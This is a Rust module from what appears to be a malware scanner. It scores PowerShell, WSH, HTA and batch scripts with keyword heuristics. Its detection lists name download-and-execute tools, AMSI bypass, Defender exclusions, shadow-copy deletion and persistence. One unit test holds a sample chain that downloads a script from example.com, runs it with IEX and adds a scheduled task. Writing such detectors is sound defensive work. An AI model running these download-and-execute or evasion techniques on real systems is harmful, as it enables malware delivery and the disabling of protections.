//! Heuristics for scripts: PowerShell, VBScript/JScript, WSH, HTA and batch.
//! These findings are advisory (Suspicious at most); high-confidence chains
//! are covered by YARA rules.

use crate::filetype::FileKind;
use crate::model::Evidence;
use crate::strings::{decode_text, matched};

fn any(hay: &str, needles: &[&str]) -> bool {
    matched(hay, needles).len() > 0
}

fn count_occurrences(hay: &str, needle: &str) -> usize {
    hay.matches(needle).count()
}

/// Longest run of base64 alphabet characters.
fn longest_base64_run(text: &str) -> usize {
    let mut best = 0usize;
    let mut cur = 0usize;
    for b in text.bytes() {
        if b.is_ascii_alphanumeric() || b == b'+' || b == b'/' || b == b'=' {
            cur += 1;
            best = best.max(cur);
        } else {
            cur = 0;
        }
    }
    best
}

fn common_script_indicators(hay: &str, ev: &mut Vec<Evidence>) {
    if hay.contains("vssadmin") && hay.contains("delete") && hay.contains("shadows") {
        ev.push(Evidence::heuristic(
            "script",
            "Удаление теневых копий",
            "Сценарий обращается к vssadmin delete shadows",
            28,
        ));
    }
    if hay.contains("set-mppreference") || hay.contains("add-mppreference") {
        if hay.contains("disablerealtimemonitoring")
            || hay.contains("exclusionpath")
            || hay.contains("exclusionprocess")
            || hay.contains("disableioavprotection")
        {
            ev.push(Evidence::heuristic(
                "script",
                "Отключение защиты Defender",
                "Сценарий меняет настройки Microsoft Defender или добавляет исключения",
                24,
            ));
        }
    }
}

fn analyze_powershell(hay: &str, text: &str, ev: &mut Vec<Evidence>) {
    let download = any(
        hay,
        &[
            "downloadstring",
            "downloadfile",
            "downloaddata",
            "invoke-webrequest",
            "iwr ",
            "invoke-restmethod",
            "net.webclient",
            "start-bitstransfer",
            "system.net.http",
            "webclient",
        ],
    );
    let execute = any(
        hay,
        &["invoke-expression", "iex ", "iex(", "|iex", "| iex", "iex $", "& (", "start-process"],
    );
    let stealth = any(
        hay,
        &[
            "-windowstyle hidden",
            "-w hidden",
            "-window hidden",
            "executionpolicy bypass",
            "-ep bypass",
            "-nop",
            "-noni",
            "-noninteractive",
            " -hidden",
        ],
    );
    let encoded = any(hay, &["-encodedcommand", " -enc ", " -enc\"", " -e ", "frombase64string"]);
    let amsi = any(
        hay,
        &[
            "amsiinitfailed",
            "amsiscanbuffer",
            "amsiutils",
            "amsicontext",
            "[ref].assembly.gettype",
        ],
    );
    let persistence = any(
        hay,
        &[
            "schtasks",
            r"currentversion\run",
            "new-service",
            "register-scheduledtask",
            "commandlineeventconsumer",
            "startup",
        ],
    );

    let mut chain = 0;
    if download {
        ev.push(Evidence::heuristic(
            "script",
            "Загрузка данных из сети",
            "Сценарий использует функции загрузки (WebClient, Invoke-WebRequest и подобные)",
            10,
        ));
        chain += 1;
    }
    if execute {
        ev.push(Evidence::heuristic(
            "script",
            "Выполнение полученного кода",
            "Сценарий запускает код через Invoke-Expression, IEX или Start-Process",
            8,
        ));
        chain += 1;
    }
    if download && execute {
        // Downloading an installer and launching it is common in legitimate
        // setup scripts, so the bare combination stays at "Notice" level.
        // Hidden/encoded execution or persistence is needed for "Suspicious".
        ev.push(Evidence::heuristic(
            "script",
            "Связка «скачать и выполнить»",
            "Загрузка из сети сочетается с выполнением кода в одном сценарии",
            8,
        ));
    }
    if stealth {
        ev.push(Evidence::heuristic(
            "script",
            "Скрытый запуск",
            "Используются флаги Hidden, Bypass, NoProfile или NonInteractive",
            10,
        ));
        if chain > 0 {
            chain += 1;
        }
    }
    if encoded {
        let pts = if chain > 0 { 12 } else { 5 };
        ev.push(Evidence::heuristic(
            "script",
            "Закодированная команда",
            "Сценарий использует Base64 или -EncodedCommand",
            pts,
        ));
        if chain > 0 {
            chain += 1;
        }
    }
    if amsi {
        ev.push(Evidence::heuristic(
            "script",
            "Обход AMSI",
            "Найдены обращения к внутренним структурам AMSI (amsiInitFailed, AmsiScanBuffer и подобные)",
            26,
        ));
    }
    if persistence {
        let pts = if chain > 0 { 10 } else { 5 };
        ev.push(Evidence::heuristic(
            "script",
            "Закрепление в системе",
            "Сценарий создаёт задачу, службу или запись автозагрузки",
            pts,
        ));
    }
    let mut obf = 0;
    let backticks = count_occurrences(text, "`");
    if backticks > 25 {
        obf += 1;
    }
    if hay.contains("fromcharcode") || hay.contains("[char]") {
        obf += 1;
    }
    if hay.contains("-join") && (hay.contains("[char]") || hay.contains("fromcharcode") || backticks > 10) {
        obf += 1;
    }
    if hay.contains("invoke-obfuscation") {
        obf += 2;
    }
    let longest_line = text.lines().map(|l| l.len()).max().unwrap_or(0);
    if longest_line > 1500 {
        ev.push(Evidence::heuristic(
            "script",
            "Аномально длинная строка",
            format!("Одна строка занимает {longest_line} символов — возможна обфускация"),
            4,
        ));
    }
    if obf >= 2 {
        ev.push(Evidence::heuristic(
            "script",
            "Обфускация кода",
            "Обратные кавычки, [char], -join или Invoke-Obfuscation в заметном количестве",
            if obf >= 3 { 14 } else { 9 },
        ));
    }
    if chain >= 2 && (stealth || encoded) {
        ev.push(Evidence::heuristic(
            "script",
            "Скрытая загрузка с выполнением",
            "Несколько независимых признаков указывают на вредоносную цепочку",
            12,
        ));
    }
}

fn analyze_wsh(hay: &str, text: &str, ev: &mut Vec<Evidence>) {
    let exec_objs = any(
        hay,
        &[
            "wscript.shell",
            "shell.application",
            "scripting.filesystemobject",
            "createobject(\"wscript.shell\")",
        ],
    );
    let network = any(
        hay,
        &[
            "msxml2.xmlhttp",
            "microsoft.xmlhttp",
            "winhttp.winhttprequest",
            "msxml2.serverxmlhttp",
            "adodb.stream",
            "internetexplorer.application",
        ],
    );
    let run = any(hay, &[".run ", ".run(", ".exec ", ".exec(", "shellexecute", "exec("]);
    if network {
        ev.push(Evidence::heuristic(
            "script",
            "Сетевые объекты Windows Script Host",
            "Сценарий создаёт XMLHTTP/WinHTTP-запросы или использует ADODB.Stream для сохранения файла",
            12,
        ));
    }
    if exec_objs && run {
        ev.push(Evidence::heuristic(
            "script",
            "Запуск программ из сценария",
            "Сценарий использует WScript.Shell или Shell.Application для запуска команд",
            10,
        ));
    }
    if network && exec_objs && run {
        ev.push(Evidence::heuristic(
            "script",
            "Связка «скачать и запустить»",
            "Сетевые объекты, WScript.Shell и запуск команд встречаются вместе",
            12,
        ));
    }
    let chr_count = count_occurrences(hay, "chr(") + count_occurrences(hay, "chrw(");
    if chr_count > 20 || (hay.contains("fromcharcode") && hay.contains("eval")) {
        ev.push(Evidence::heuristic(
            "script",
            "Обфускация через Char/Eval",
            format!("Много вызовов Chr/FromCharCode ({chr_count}) или Eval — типично для обфусцированных скриптов"),
            12,
        ));
    }
    // Only treat PowerShell launch as a WSH indicator when the file actually
    // uses Windows Script Host automation objects; otherwise large JS bundles
    // with editor keyword lists produce false positives.
    if (exec_objs || hay.contains("activexobject") || hay.contains("wscript"))
        && hay.contains("powershell")
        && any(hay, &["-enc ", "-encodedcommand", "-w hidden", "windowstyle hidden", "downloadstring", "frombase64string"])
    {
        ev.push(Evidence::heuristic(
            "script",
            "Запуск скрытого PowerShell",
            "Сценарий запускает PowerShell с закодированной или скрытой командой",
            18,
        ));
    }
    let longest_line = text.lines().map(|l| l.len()).max().unwrap_or(0);
    if longest_line > 1000 {
        ev.push(Evidence::heuristic(
            "script",
            "Аномально длинная строка",
            format!("Одна строка занимает {longest_line} символов"),
            5,
        ));
    }
}

fn analyze_batch(hay: &str, text: &str, ev: &mut Vec<Evidence>) {
    let download = any(
        hay,
        &[
            "certutil -urlcache",
            "certutil -decode",
            "bitsadmin /transfer",
            "curl -o",
            "curl.exe -o",
            "powershell -c",
            "powershell -command",
            "invoke-webrequest",
        ],
    );
    let exec = any(
        hay,
        &["start ", "call ", "powershell", "wscript", "cscript", "mshta", "rundll32", "regsvr32"],
    );
    let stealth = any(hay, &["-enc", "-w hidden", "-windowstyle hidden", "bypass", "frombase64string"]);
    if download && exec {
        ev.push(Evidence::heuristic(
            "batch",
            "Загрузка и запуск из командного файла",
            "Командный файл скачивает данные (certutil, bitsadmin, curl, PowerShell) и запускает их",
            22,
        ));
    }
    if stealth {
        ev.push(Evidence::heuristic(
            "batch",
            "Скрытый или закодированный запуск",
            "В командном файле есть PowerShell с Hidden, Bypass или Base64",
            15,
        ));
    }
    if hay.contains("mshta") && (hay.contains("http") || hay.contains("javascript:")) {
        ev.push(Evidence::heuristic(
            "batch",
            "Запуск HTA из сети",
            "Командный файл вызывает mshta с внешним адресом или javascript:",
            20,
        ));
    }
    if hay.contains("regsvr32") && hay.contains("/i:http") {
        ev.push(Evidence::heuristic(
            "batch",
            "Squiblydoo (regsvr32 с URL)",
            "Запуск regsvr32 /i:http… — обход AppLocker",
            20,
        ));
    }
    let _ = text;
}

pub fn analyze_script(kind: &FileKind, data: &[u8]) -> Vec<Evidence> {
    let mut ev = Vec::new();
    let bytes = &data[..data.len().min(2 * 1024 * 1024)];
    let text = decode_text(bytes);
    let hay = text.to_lowercase();
    common_script_indicators(&hay, &mut ev);

    match kind {
        FileKind::Powershell => analyze_powershell(&hay, &text, &mut ev),
        FileKind::VbScript | FileKind::JsScript | FileKind::Wsh | FileKind::Hta => {
            analyze_wsh(&hay, &text, &mut ev);
            if kind == &FileKind::Hta && hay.contains("powershell") {
                ev.push(Evidence::heuristic(
                    "hta",
                    "HTA запускает PowerShell",
                    "Приложение HTML вызывает PowerShell",
                    12,
                ));
            }
        }
        FileKind::Batch => analyze_batch(&hay, &text, &mut ev),
        _ => {}
    }

    let b64 = longest_base64_run(&text);
    if b64 >= 120 {
        ev.push(Evidence::heuristic(
            "script",
            "Крупный блок Base64",
            format!("Найдена последовательность Base64 длиной {b64} символов"),
            6,
        ));
    }
    ev
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn clean_powershell_stays_low() {
        let script = br#"param($Path)
Get-ChildItem -Path $Path | ForEach-Object { Write-Host $_.Name }"#;
        let ev = analyze_script(&FileKind::Powershell, script);
        let total: i32 = ev.iter().map(|e| e.points).sum();
        assert!(total < 35, "clean script score too high: {total}");
    }

    #[test]
    fn clean_node_js_not_flagged() {
        let script = br#"const http = require('http');
const { exec } = require('child_process');
http.createServer((req, res) => res.end('ok')).listen(8080);"#;
        let ev = analyze_script(&FileKind::JsScript, script);
        let total: i32 = ev.iter().map(|e| e.points).sum();
        assert!(total < 10, "node script should not be flagged: {total}");
    }

    #[test]
    fn download_chain_is_suspicious_but_not_strong() {
        let script = br#"$c = New-Object Net.WebClient
IEX $c.DownloadString('http://example.com/x.ps1')
schtasks /create /tn Example /tr powershell /sc onlogon"#;
        let ev = analyze_script(&FileKind::Powershell, script);
        let total: i32 = ev.iter().map(|e| e.points).sum();
        assert!(total >= 35, "expected suspicious score, got {total}");
        assert!(ev.iter().all(|e| !e.strong));
    }

    #[test]
    fn plain_download_and_install_stays_a_notice() {
        // Like Playwright's browser installer scripts: download an MSI and
        // start msiexec. Noisy enough to log, never a Suspicious verdict.
        let script = br#"$wc = New-Object net.webclient
$wc.Downloadfile($url, "$env:temp\installer.msi")
Start-Process msiexec.exe -ArgumentList "/i installer.msi" -Wait"#;
        let ev = analyze_script(&FileKind::Powershell, script);
        let total: i32 = ev.iter().map(|e| e.points).sum();
        assert!(total < 35, "expected notice, got {total}");
    }
}
